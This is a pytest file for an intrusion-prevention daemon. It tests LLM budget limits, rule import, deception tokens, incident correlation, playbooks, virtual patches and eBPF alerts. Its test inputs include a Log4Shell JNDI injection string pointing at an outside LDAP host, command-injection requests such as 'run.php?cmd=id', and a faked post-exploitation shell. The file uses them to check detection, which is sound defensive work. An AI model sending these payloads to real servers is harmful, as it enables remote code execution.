"""The daemon with every advanced feature switched on (fake nft runner, no network listeners)."""
import json
import time

import pytest

from port_authority.daemon import Daemon
from port_authority.engine.pipeline import Observation
from port_authority.llm.providers import LLMResult

from .conftest import FakeRunner

USERS = {0: ("root", []), 1000: ("alice", ["port-authority-admin"]), 1001: ("bob", ["port-authority"])}


class ScriptedProvider:
    name, model = "fake", "fake-1"

    def __init__(self):
        self.replies = []
        self.calls = 0

    def complete_usage(self, system, user, max_tokens=400):
        self.calls += 1
        text = self.replies.pop(0) if self.replies else json.dumps(
            {"verdict": "malicious", "confidence": 0.9, "attack_type": "rce", "reasoning": "x",
             "recommended_action": "monitor"})
        return LLMResult(text, 200, 40)


@pytest.fixture
def daemon(tmp_path, monkeypatch):
    rules = tmp_path / "test.rules"
    rules.write_text('alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"ET WEB_SPECIFIC_APPS Acme RCE"; '
                     'flow:to_server; http.uri; content:"/acme/run.php?cmd="; classtype:web-application-attack; '
                     'sid:9100001; rev:1;)\n')
    cfg = tmp_path / "config.toml"
    cfg.write_text(f"""
[general]
state_dir = "{tmp_path / 'state'}"
mode = "enforce"
[engine]
custom_rules_dir = ""
[llm]
enabled = true
provider = "ollama"
model = "x"
daily_token_budget = 2000
monthly_token_budget = 100000
[deception]
enabled = true
[campaigns]
enabled = true
min_sources = 3
[correlation]
enabled = true
[patches]
enabled = true
[suricata]
enabled = true
[fingerprints]
enabled = true
[cve]
enabled = true
[tarpit]
enabled = true
redirect_banned_ssh = [22]
[playbooks]
enabled = true
snapshot_dir = "{tmp_path / 'snap'}"
[[playbooks.rules]]
name = "ban on critical incident"
on = ["alert:incident"]
contains = "critical"
actions = ["notify"]
approval = "auto"
""")
    provider = ScriptedProvider()
    d = Daemon(str(cfg), str(tmp_path / "secrets.toml"), socket_path=str(tmp_path / "pa.sock"), runner=FakeRunner(),
               require_root=False, enable_sensors=False, enable_network=False,
               group_lookup=lambda u, g: USERS.get(u, ("x", [])))
    monkeypatch.setattr(d, "_provider_factory", lambda: provider)
    d.setup()
    d.provider = provider
    d.rules_file = rules
    yield d
    d.shutdown()


def call(d, uid, cmd, **args):
    return d.dispatch(d.authorizer.identify(uid, uid), cmd, args)


def test_status_and_gauges_include_advanced(daemon):
    st = call(daemon, 1001, "status")["result"]["advanced"]
    assert st["llm_budget"]["today"]["budget"] == 2000 and "incidents_open" in st
    names = {g[0] for g in daemon._gauges()}
    assert {"pa_llm_tokens", "pa_llm_budget_percent", "pa_incidents_open"} <= names
    script = daemon.firewall.runner.scripts[-1]
    assert "tarpit_redirect" in script and "redirect to :2222" in script


def test_llm_budget_commands_and_hard_stop(daemon):
    assert call(daemon, 1000, "llm.test")["ok"]
    usage = call(daemon, 1001, "llm.usage")["result"]
    assert usage["today"]["tokens"] == 240 and usage["by_purpose_today"]["test"]["requests"] == 1
    assert not call(daemon, 1001, "llm.pause")["ok"]  # viewers cannot
    assert call(daemon, 1000, "llm.pause")["result"]["paused"]
    res = call(daemon, 1000, "llm.test")
    assert not res["ok"] and "paused" in res["error"]
    calls = daemon.provider.calls
    call(daemon, 1000, "llm.resume")
    for _ in range(10):
        call(daemon, 1000, "llm.test")
    # 2000-token daily budget: the guard stops well before 10 more calls reach the provider
    assert daemon.provider.calls - calls < 10
    assert call(daemon, 1001, "llm.usage")["result"]["today"]["tokens"] <= 2000


def test_rules_import_and_detection(daemon):
    res = call(daemon, 1000, "rules.import", source=str(daemon.rules_file))
    assert res["ok"] and res["result"]["loaded"] == 1
    r = call(daemon, 1001, "analyze", text="GET /acme/run.php?cmd=id HTTP/1.1\nHost: x")["result"]
    assert r["score"] >= 85 and any("ET-9100001" in x for x in r["reasons"])
    call(daemon, 1000, "rules.disable", sid="ET-9100001")
    r = call(daemon, 1001, "analyze", text="GET /acme/run.php?cmd=id HTTP/1.1\nHost: x")["result"]
    assert not any("ET-9100001" in x for x in r["reasons"])


def test_deception_flow_and_incident(daemon):
    tok = call(daemon, 1000, "deception.generate")["result"]
    assert tok["username"].startswith("svc_backup_")
    obs = Observation(sensor="weblog", src_ip="198.51.100.20", dst_port=443,
                      text="GET /admin-portal-old/ HTTP/1.1\nHost: x")
    d = daemon.pipeline.evaluate(obs)
    assert d.score >= 95 and daemon.lists.is_banned("198.51.100.20")
    incidents = call(daemon, 1001, "incidents.list")["result"]
    assert incidents and incidents[0]["key"] == "198.51.100.20"


def test_post_exploitation_links_and_playbook(daemon):
    alerts = []
    daemon.bus.subscribe("alert", lambda t, p: alerts.append(p))
    daemon.pipeline.evaluate(Observation(sensor="weblog", src_ip="198.51.100.30", dst_port=8080,
                                         text="GET /?x=${jndi:ldap://198.51.100.30/a} HTTP/1.1\nHost: x"))
    from port_authority.sensors.runtime import ProcInfo
    daemon._report_runtime(ProcInfo(pid=4242, comm="sh", exe="/usr/bin/dash", cmdline="sh -c id"),
                           ProcInfo(pid=4000, comm="java", exe="/usr/bin/java", uid=999), 95,
                           "post-exploitation: service java[4000] started /usr/bin/dash")
    inc = call(daemon, 1001, "incidents.list", min_severity="critical")["result"]
    assert inc and inc[0]["key"] == "198.51.100.30" and "post_exploit" in inc[0]["stages"]
    kinds = [a["kind"] for a in alerts]
    assert "runtime" in kinds and "incident" in kinds and "playbook" in kinds
    assert call(daemon, 1001, "playbook.status")["result"]["recent"][-1]["rule"] == "ban on critical incident"


def test_investigate_viewer_gets_no_llm_admin_does(daemon):
    daemon.lists.ban("198.51.100.40", ttl=600, reason="x")
    daemon.store.add_event(ts=time.time(), sensor="weblog", src_ip="198.51.100.40", score=90, action="banned",
                           reasons=["x"], excerpt="GET /x")
    v = call(daemon, 1001, "investigate", ip="198.51.100.40")["result"]
    assert v["banned"] and "assessment" not in v
    daemon.provider.replies = ["Hostile scanner; keep the ban."]
    a = call(daemon, 1000, "investigate", ip="198.51.100.40")["result"]
    assert a["assessment"].startswith("Hostile")


def test_ask_is_admin_only_and_uses_budget(daemon):
    assert not call(daemon, 1001, "ask", question="anything?")["ok"]
    daemon.provider.replies = ['{"op": "bans"}', "No bans."]
    res = call(daemon, 1000, "ask", question="who is banned?")
    assert res["ok"] and res["result"]["answer"] == "No bans."


def test_patch_add_and_approve(daemon):
    res = call(daemon, 1000, "patch.add", pattern=r"/acme-legacy/[a-z]+\.cgi\?debug=", name="acme debug",
               sample="GET /acme-legacy/admin.cgi?debug=1 HTTP/1.1", approve=True)
    assert res["ok"], res
    r = call(daemon, 1001, "analyze", text="GET /acme-legacy/run.cgi?debug=1 HTTP/1.1")["result"]
    assert any("virtual patch" in x for x in r["reasons"])
    bad = call(daemon, 1000, "patch.add", pattern="(a+)+", sample="aaa")
    assert not bad["ok"] and "nested" in bad["error"]
    assert not call(daemon, 1000, "patch.approve", id="VP-999")["ok"]


def test_reload_keeps_hooks(daemon):
    call(daemon, 1000, "rules.import", source=str(daemon.rules_file))
    assert call(daemon, 1000, "config.reload")["ok"]
    r = call(daemon, 1001, "analyze", text="GET /acme/run.php?cmd=id HTTP/1.1\nHost: x")["result"]
    assert any("ET-9100001" in x for x in r["reasons"])


def test_hub_enroll_is_root_only(daemon):
    res = call(daemon, 1000, "hub.enroll", url="https://hub.example:9880", token="x")
    assert not res["ok"] and "root" in res["error"]


def test_cli_renderers_accept_real_daemon_output(daemon):
    """Every renderer must work on what the daemon actually returns (guards against key mismatches)."""
    from port_authority import cli, cli_advanced as ca
    call(daemon, 1000, "llm.test")
    daemon.pipeline.evaluate(Observation(sensor="weblog", src_ip="198.51.100.50", dst_port=443,
                                         text="GET /admin-portal-old/ HTTP/1.1\nHost: x"))
    daemon.lists.ban("198.51.100.51", ttl=60, reason="x")
    status = call(daemon, 1001, "status")["result"]
    assert "llm budget" in cli._render_status(status)
    assert "tokens" in ca.render_usage(call(daemon, 1001, "llm.usage")["result"])
    incidents = call(daemon, 1001, "incidents.list")["result"]
    assert ca.render_incidents(incidents) and ca.render_incident(incidents[0])
    assert ca.render_dossier(call(daemon, 1001, "investigate", ip="198.51.100.50")["result"])
    assert ca.render_cve(call(daemon, 1001, "cve.status")["result"])
    assert ca.render_patches(call(daemon, 1001, "patch.list")["result"]) is not None


def test_ebpf_findings_flow_into_incidents(daemon):
    from port_authority.cli_advanced import render_ebpf
    from port_authority.sensors.runtime import ProcInfo
    assert call(daemon, 1001, "ebpf.status")["result"] == {"enabled": False}
    assert "disabled" in render_ebpf({"enabled": False})
    daemon.pipeline.evaluate(Observation(sensor="weblog", src_ip="198.51.100.60", dst_port=8080,
                                         text="GET /?x=${jndi:ldap://198.51.100.60/a} HTTP/1.1\nHost: x"))
    daemon._report_ebpf(ProcInfo(pid=777, comm="java", exe="/usr/bin/java"), 95,
                        "shellcode: code running from anonymous memory in java[777] asked for executable memory")
    ev = call(daemon, 1001, "events.list", limit=1)["result"][0]
    assert ev["sensor"] == "ebpf" and ev["process"] == "java[777]"
    inc = call(daemon, 1001, "incidents.list", min_severity="critical")["result"]
    assert inc and inc[0]["key"] == "198.51.100.60" and daemon.lists.is_banned("198.51.100.60")
    text = render_ebpf({"enabled": True, "running": True, "learning": False, "watched": 3, "protected": 5, "events": 9,
                        "findings": 1, "block_requested": True, "blocking": False,
                        "hooks": {"creds": "fentry", "connect": "unavailable: x"}})
    assert "unavailable on this kernel: connect" in text and "blocking: unavailable" in text
